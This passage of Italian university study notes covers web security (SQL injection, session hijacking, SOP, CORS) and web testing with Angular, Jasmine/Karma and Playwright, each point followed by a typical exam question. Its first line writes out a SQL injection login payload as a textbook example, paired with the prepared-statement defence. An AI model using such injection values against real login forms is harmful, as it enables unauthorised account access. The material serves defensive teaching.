   **Domanda tipica:** «Spiega la SQLi con l'esempio del login» → `luigi@webtech-sh.op' --` chiude la stringa e commenta il controllo password; la difesa sono i prepared statements con $1/$2 e bind (Sequelize), perché il valore non viene mai ri-processato come SQL. È l'esempio esatto degli appunti.

10. **Session hijacking.** È il furto dell'identificatore di sessione (cookie rubato via XSS o sniffing), con cui l'attaccante impersona l'utente. Le difese sono: cookie HttpOnly, Secure e SameSite, rigenerazione della sessione al login, timeout.

11. **Validazione input.** La validazione client-side serve per la UX, ma è aggirabile (devtools, curl): la validazione di sicurezza è sempre server-side. La regola è che ci si fida solo del server; il client è solo comfort.

    **Domanda tipica:** «Basta validare lato client?» → No, è aggirabile (devtools/richiesta diretta); il server deve ri-validare tutto; il client serve solo per la UX. È un principio non negoziabile.

12. **SOP (Same-Origin Policy).** Il browser impedisce a una pagina di leggere risposte di un'altra origine. Un'origine è la tripletta protocollo + host + porta. Sulla tabella degli appunti relativa a store.webtech.com: stessa origine = stesso protocollo + stesso host + stessa porta; cambia uno dei tre e l'origine è diversa, con blocco della lettura. L'eccezione è che le richieste "semplici" (per esempio i form) partono, ma la risposta non è leggibile.

    **Domanda tipica:** «Definisci origine e SOP» → Origine = protocollo + host + porta; la SOP vieta la lettura cross-origin; esempio store.webtech.com. È la definizione esatta richiesta.

13. **CORS.** Il CORS è il meccanismo per consentire richieste cross-origin in modo controllato: il browser invia l'header `Origin`, e il server risponde con `Access-Control-Allow-Origin` (dominio specifico o `*`). Senza header appropriato il browser blocca la risposta. Il default è proibito; `*` abilita tutti ma non è compatibile con le credenziali.

    **Domanda tipica:** «Come funziona CORS?» → Header Origin dalla pagina, Access-Control-Allow-Origin dal server; senza, il browser blocca; `*` significa tutti ma è incompatibile con cookie/credenziali. È la coppia di header da citare.

14. **Difese difensive riassuntive.** Complementari alle difese sopra: output encoding per contesto, CSP, cookie flags, rate limiting, log e monitoring. Si citano come misure di complemento.

## Lezione 33 — Web Testing

### Fondamenti di testing

1. **Verifica statica vs dinamica.** Esistono due grandi modi di verificare un software. La verifica statica è l'analisi del codice senza eseguirlo: code review, taint analysis, model checking, linting. La verifica dinamica è l'esecuzione del codice con input reali, cioè il testing. Le due si completano a vicenda: la statica trova difetti strutturali nel codice, la dinamica rivela il comportamento reale del sistema.

   **Domanda tipica:** «Statica vs dinamica?» → La statica analizza senza eseguire (review, taint analysis, model checking, linting); la dinamica esegue con input (testing); sono complementari. È la classificazione di base.

2. **Definizione di test.** Un test verifica che un SUT (System Under Test) si comporti come atteso. Si articola in tre fasi: Arrange, che prepara lo stato e le dipendenze; Act, che esegue l'azione; Assert, che verifica l'output. La struttura organizzativa è la testing pyramid: molti unit test alla base (veloci, isolati) e pochi test E2E in vetta (lenti, fragili), perché la piramide bilancia costo e copertura.

   **Domanda tipica:** «Fasi di un test e piramide» → Arrange/Act/Assert; la piramide ha base larga di unit test e vetta stretta di E2E, perché i test E2E sono lenti e fragili. È la struttura standard del testing.

3. **Sfide del testing web.** Le web app sono difficili da testare per tre ragioni. Primo: sono asincrone (risposte di rete, animazioni: il test non sa quando finisce l'operazione). Secondo: hanno dipendenze esterne (API, database, servizi di terzi). Terzo: sono fragili o flaky, cioè lo stesso test può passare e fallire senza modifiche al codice (per tempi e rete). Le mitigazioni sono i test double, le waiting strategies e l'isolamento.

   **Domanda tipica:** «Perché le web app sono difficili da testare?» → Asincronia, dipendenze esterne, flakiness; si risponde con test double, waiting strategies, isolamento. È il motivo di tutta la lezione.

### Unit testing in Angular

4. **Unit testing Angular.** Il framework è doppio: Jasmine per le asserzioni, Karma come runner dei browser. Ogni test sta in un file `<nome-componente>.spec.ts`. La struttura è: `describe` per il gruppo di test, `beforeEach` per il setup, `it` per il singolo caso, `expect(...).toBe/toEqual` per le asserzioni. L'iniezione delle dipendenze avviene con `TestBed.configureTestingModule` e `TestBed.inject(Servizio)` per ottenere il componente o il servizio. Per eseguire si usa `ng test` (in watch). Un test tipico è:

   ```ts
describe('CalculatorService', () => {
  beforeEach(() => {
    TestBed.configureTestingModule({});
    service = TestBed.inject(CalculatorService);
  });
  it('should sum two positive numbers correctly', () => {
    expect(service.sum(42, 58)).toBe(100);
  });
});
```

   **Domanda tipica:** «Come si scrive un unit test in Angular?» → Un file spec.ts con describe/beforeEach/it/expect, TestBed.inject per l'iniezione, eseguito con ng test; citare Jasmine (asserzioni) e Karma (runner). È la ricetta pratica.

5. **Test double e spy.** Le dipendenze si sostituiscono con dei doppi di test; lo spy è il doppi che traccia e controlla il comportamento. Si crea con `jasmine.createSpyObj('TodoService', ['getTodos'])`, poi si controlla la risposta con `spy.and.returnValue(of(todos))` per un observable di risposta. Nel template si usa `fixture.detectChanges()` per eseguire il ciclo di vita, e per interrogare il DOM si usano i `DebugElement` (per esempio `queryAll(By.css(...))`). Un esempio concreto:

   ```js
restBackendSpy = jasmine.createSpyObj('RestBackendService', ['getTodos']);
restBackendSpy.getTodos.and.returnValue(of(todos));
```

   **Domanda tipica:** «Cos'è uno spy e a cosa serve?» → È un doppio di dipendenza con comportamento controllato (createSpyObj + and.returnValue); isola il componente dalla vera dipendenza, con fixture.detectChanges() per il rendering. È il meccanismo di isolamento.

6. **Code coverage.** La coverage misura quante righe e rami di codice vengono eseguiti dai test. Il comando è `ng test --no-watch --code-coverage` e il report si trova in `/coverage`. Le metriche sono quattro: Statements, Branches, Functions, Lines. Attenzione alla limitazione: la coverage indica cosa NON è testato, ma non garantisce la correttezza del codice.

   **Domanda tipica:** «Cos'è la coverage e le sue metriche?» → È la percentuale di codice eseguito dai test; metriche Statements/Branches/Functions/Lines, report in /coverage; non prova la correttezza. È la limitazione da citare.

### Test E2E

7. **E2E testing.** Il test end-to-end testa l'applicazione come la usa l'utente, con flussi completi via UI. Ci sono due approcci: via REST API (veloce, ma non testa la UI) oppure via pagine reali (lento ma realistico). Ogni passo consiste nel selezionare un elemento e interagire con esso (click, fill), usando i locator del punto successivo.

   **Domanda tipica:** «Che cos'è un test E2E e i suoi due approcci?» → Testa l'app come l'utente: via REST API (veloce, non testa la UI) o via pagine reali (lento, realistico); ogni step è seleziona elemento + interagisci. Distingue i due livelli di test E2E.

8. **Locator.** Il locator è il modo di individare un elemento nella pagina. Esistono tre strategie: coordinate assolute (fragili, perché cambiano con layout e risoluzione), visual-based (per esempio SikuliX, che cerca immagini), e layout/DOM-based (CSS, XPath, testo). Il compromesso è: né troppo generico (selezionerebbe elementi sbagliati), né troppo specifico (si romperebbe a ogni modifica). In Playwright la via moderna sono i locator semantici (getByText ecc., punto 13).

   **Domanda tipica:** «Tre strategie di locator e il compromesso?» → Coordinate, visual, layout-based; né troppo generico né troppo specifico; i semantici di Playwright sono la via moderna. È il compromesso citato testualmente.

9. **Flakiness.** La flakiness è la proprietà dei test non deterministici: passano e falliscono a parità di codice. Le cause sono la dipendenza dai tempi (rete, animazioni), lo stato condiviso tra test e l'ordine di esecuzione. La mitigazione è con le waiting strategies (attesa esplicita dello stato, non sleep), l'isolamento e il divieto di carry-over tra test.

   **Domanda tipica:** «Cos'è la flakiness e come si mitiga?» → Test non deterministico che passa/fallisce a parità di codice; cause: tempi (rete, animazioni), stato condiviso, ordine; mitigazione: waiting strategies esplicite, isolamento, no carry-over. È il problema pratico dei test web.

10. **Fragilità.** La fragilità è diversa dalla flakiness: il test fallisce per modifiche legittime alla UI (cambio di selettore o di testo) quando i locator sono rigidi. La distinzione è netta: fragilità = fallimento deterministico su un cambio reale della UI; flakiness = fallimento casuale a parità di codice. La mitigazione della fragilità sono i locator semantici stabili.

    **Domanda tipica:** «Fragilità vs flakiness?» → Fragilità = fallimento deterministico su modifiche legittime della UI con locator rigidi; flakiness = fallimento casuale a parità di codice; per la fragilità si usano locator semantici stabili. È la distinzione richiesta d'esame.

11. **Isolamento E2E.** Ogni test E2E deve partire da uno stato pulito, e l'ordine di esecuzione non deve influire sui risultati: i test devono essere eseguibili in qualunque ordine, anche in parallelo. Le due strategie sono: start from scratch (nuovo ambiente o database per ogni test) oppure clean-up (ripristino dello stato dopo ogni test). Non deve esserci carry-over di dati tra test.

    **Domanda tipica:** «Come si isola un test E2E?» → Stato iniziale garantito con start from scratch o clean-up; ordine invariante, e parallelizzazione possibile solo con isolamento. È il requisito di ordine e parallelismo.

### Playwright

12. **Playwright.** Playwright è il framework E2E di Microsoft, rilasciato il 31 gennaio 2020; supporta TS/JS, C#, Java e Python. La storia dei concorrenti è: Selenium (2009), Cypress (2014), Puppeteer (2017, solo Chrome). Il setup è `npm init playwright@latest`. Due concetti chiave: il BrowserContext è un contesto incognito e isolato per test (niente stato condiviso), e le Test Fixtures con `{ page }` nel corpo del test danno la pagina già pronta. Un primo test è:

    ```ts
import { test, expect } from '@playwright/test';
test('has title', async ({ page }) => {
  await page.goto('https://playwright.dev/');
  await expect(page).toHaveTitle(/Playwright/);
});
```

    **Domanda tipica:** «Cos'è Playwright e i suoi elementi base?» → E2E di Microsoft del 31/1/2020, linguaggi TS/JS/C#/Java/Python, setup con npm init playwright@latest; BrowserContext incognito e fixture { page }. È la definizione del tool.

13. **Locator e azioni in Playwright.** I locator sono semantici: `getByText`, `getByLabel`, `getByPlaceholder`, `getByAltText`, `getByTitle`, `getByTestId` (rete di sicurezza per elementi senza testo o label). Le azioni sono: `fill`, `clear`, `press`, `check`, `selectOption`, `click`, `dblclick`. I matcher e le asserzioni sono: `toBeVisible`, `toContainText`, `toHaveClass`, `toBeDisabled`, `toBeEmpty`, `toBeInViewport`, `toBeDefined`.

    **Domanda tipica:** «Locator e azioni Playwright?» → Elenco dei getBy*, le azioni fill/click/... e i matcher; getByTestId come fallback. È la memoria operativa del framework.

14. **Capture and Replay / Test Generator.** Playwright ha un Test Generator che registra le azioni dell'utente e genera il codice corrispondente. Ma il codice generato è un punto di partenza, non il test finale: va ripulito con locator stabili, asserzioni e isolamento. Il replay da solo non basta come suite di test.

    **Domanda tipica:** «A cosa serve il Test Generator di Playwright?» → Registra le azioni e genera codice; il codice generato è un punto di partenza da ripulire (locator stabili, asserzioni, isolamento), non il test finale. È il limite del capture-replay.

### Confronti e livello di regressione

15. **Test manuale vs automatizzato.** Il test manuale è esplorativo, adatto a valutare l'usabilità e a coprire casi rari: il costo per esecuzione è alto, ma dà una copertura di giudizio umano. Il test automatizzato è ripetitivo, adatto alla regressione: è veloce, ma costa da scrivere e da mantenere, e non valuta l'usabilità. La regola è: automatizzare ciò che è ripetibile e critico; lasciare al manuale la scoperta.

    **Domanda tipica:** «Manuale o automatizzato?» → Il manuale è esplorativo, usabilità, casi rari (costoso per esecuzione, giudizio umano); l'automatizzato è ripetitivo, regressione, veloce (costoso da scrivere/mantenere, non valuta usabilità); si automatizza ciò che è ripetibile e critico. È la scelta motivata.

16. **Asserzioni custom.** Oltre ai matcher di Playwright si possono scrivere asserzioni su stato (database, API) per verifiche non visibili in UI.

17. **Smoke test.** Lo smoke test è il sottoinsieme minimo di test che verifica che la build sia avviabile e funzionante prima della suite completa: è un livello di regressione leggera.

